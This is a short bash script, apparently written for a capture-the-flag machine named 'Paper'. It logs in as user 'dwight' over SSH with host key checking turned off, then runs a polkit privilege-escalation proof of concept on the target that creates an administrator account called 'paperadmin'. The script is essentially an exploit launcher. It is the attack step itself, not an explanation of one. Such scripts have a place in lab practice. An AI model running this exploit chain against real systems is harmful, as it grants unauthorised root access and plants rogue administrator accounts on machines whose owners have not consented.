#!/usr/bin/env bash
set -euo pipefail

: "${PASSWORD:?Dwight SSH password is required}"
: "${ADMIN_PASSWORD:?Administrator password is required}"
: "${TARGET_IP:?TARGET_IP is required}"

SSH_USER="${SSH_USER:-dwight}"
SSH_OPTIONS=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8)
REMOTE_COMMAND="bash /tmp/paper-polkit-poc.sh -u=paperadmin -p='$ADMIN_PASSWORD' -f=y"

sshpass -p "$PASSWORD" ssh "${SSH_OPTIONS[@]}" \
  "$SSH_USER@$TARGET_IP" "$REMOTE_COMMAND"
